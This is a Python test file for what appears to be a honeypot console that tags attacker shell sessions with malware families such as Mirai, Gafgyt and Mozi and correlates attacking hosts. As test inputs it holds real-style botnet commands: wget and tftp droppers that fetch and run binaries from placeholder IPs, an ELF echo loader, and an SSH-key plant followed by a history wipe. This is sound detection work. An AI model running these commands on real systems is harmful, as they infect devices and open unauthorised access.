import json

from test_console_v2 import make_web, rec

from flensburg.config import ShellConfig
from flensburg.console.correlate import Correlator, Investigations
from flensburg.console.families import match
from flensburg.console.tags import describe, intent
from flensburg.shell import Session


def tags(text):
    return [t for t, _ in match(text)]


def test_families_and_techniques():
    mirai = "enable\nsystem\nshell\nsh\n/bin/busybox ECCHI"
    assert tags(mirai) == ["family:mirai"]
    gafgyt = ("cd /tmp || cd /var/run || cd /mnt || cd /root; wget http://192.0.2.1/bins.sh; "
              "chmod 777 bins.sh; sh bins.sh; tftp 192.0.2.1 -c get mips; ./mips; ./arm7")
    assert tags(gafgyt) == ["family:gafgyt", "technique:multi-arch"]
    assert tags("wget http://192.0.2.1/Mozi.m -O /tmp/x") == ["family:mozi"]
    loader = "echo -ne '\\x7f\\x45\\x4c\\x46\\x01\\x01\\x01\\x00\\x00\\x00' >> .x"
    assert "technique:echo-loader" in tags(loader)
    # A short hex echo with no file is a check (YTVJEG, ECCHI), not a loader.
    assert "technique:echo-loader" not in tags("/bin/busybox echo -e '\\x59\\x54\\x56'")
    assert "technique:arch-probe" in tags("dd bs=52 count=1 if=/bin/ls")
    assert "technique:arch-probe" in tags("cat /bin/echo | head -n 1")
    assert tags("echo ssh-rsa AAAA >> ~/.ssh/authorized_keys; history -c") == [
        "technique:ssh-key", "technique:wipe-tracks"]
    assert tags("uname -a; cat /proc/cpuinfo") == ["technique:arch-probe"]
    assert dict(match(mirai))["family:mirai"].startswith("enable")
    assert intent("family:mirai") == "malicious"
    assert describe("technique:ssh-key")["name"] == "SSH key planted"


def test_session_records_carry_families_and_interest(tmp_path):
    hub, _ = make_web(tmp_path)
    r = rec(1, ip="192.0.2.7", port=23, kind="session")
    r["detail"] = {"handler": "shell", "logins": [["root", "xc3511"]], "logged_in": True,
                   "commands": ["enable", "system", "shell", "sh", "/bin/busybox ECCHI"]}
    hub.publish("vps", r)
    e = json.loads(hub.buffer[-1])
    assert e["fm"][0][0] == "family:mirai"
    assert "family:mirai" in e["tg"] and "family:mirai" in e["why"]


def test_shell_keeps_timing_and_replies():
    s = Session(ShellConfig())
    s.run_line("/bin/busybox ECCHI", 1200)
    s.run_line("echo hi", 1800)
    assert s.times_ms == [1200, 1800]
    assert "applet not found" in s.replies[0] and s.replies[1].startswith("hi")


def ev(ip, t, port, kind="syn", **extra):
    return {"ip": ip, "t": t, "k": kind, "dp": port, "a": "vps", "d": {}, **extra}


def test_similar_and_infrastructure():
    corr = Correlator(86400)
    t = 1_800_000_000.0
    for ip in ("192.0.2.1", "192.0.2.2", "192.0.2.3"):
        for port in (23, 80, 37215):
            corr.observe(ev(ip, t, port), now=t)
    corr.observe(ev("198.51.100.9", t, 3389), now=t)
    drop = {"urls": ["http://203.0.113.5/x.sh"], "hosts": ["203.0.113.5"], "dropper": True}
    for ip in ("192.0.2.1", "192.0.2.2"):
        corr.observe(ev(ip, t, 37215, "payload", ix=drop), now=t)
    inv = Investigations(corr)
    sim = inv.similar("192.0.2.1")
    assert sim[0]["ip"] == "192.0.2.2" and "ports 100% alike" in sim[0]["why"]
    assert all(s["ip"] != "198.51.100.9" for s in sim)
    assert inv.similar("203.0.113.200") is None
    g = inv.infrastructure("192.0.2.1")
    ids = {n["id"] for n in g["nodes"]}
    assert {"192.0.2.1", "192.0.2.2"} <= ids
    hub = next(n for n in g["nodes"] if n["type"] == "host")
    assert hub["sources"] == 2
    assert ["192.0.2.2", hub["id"]] in g["edges"]
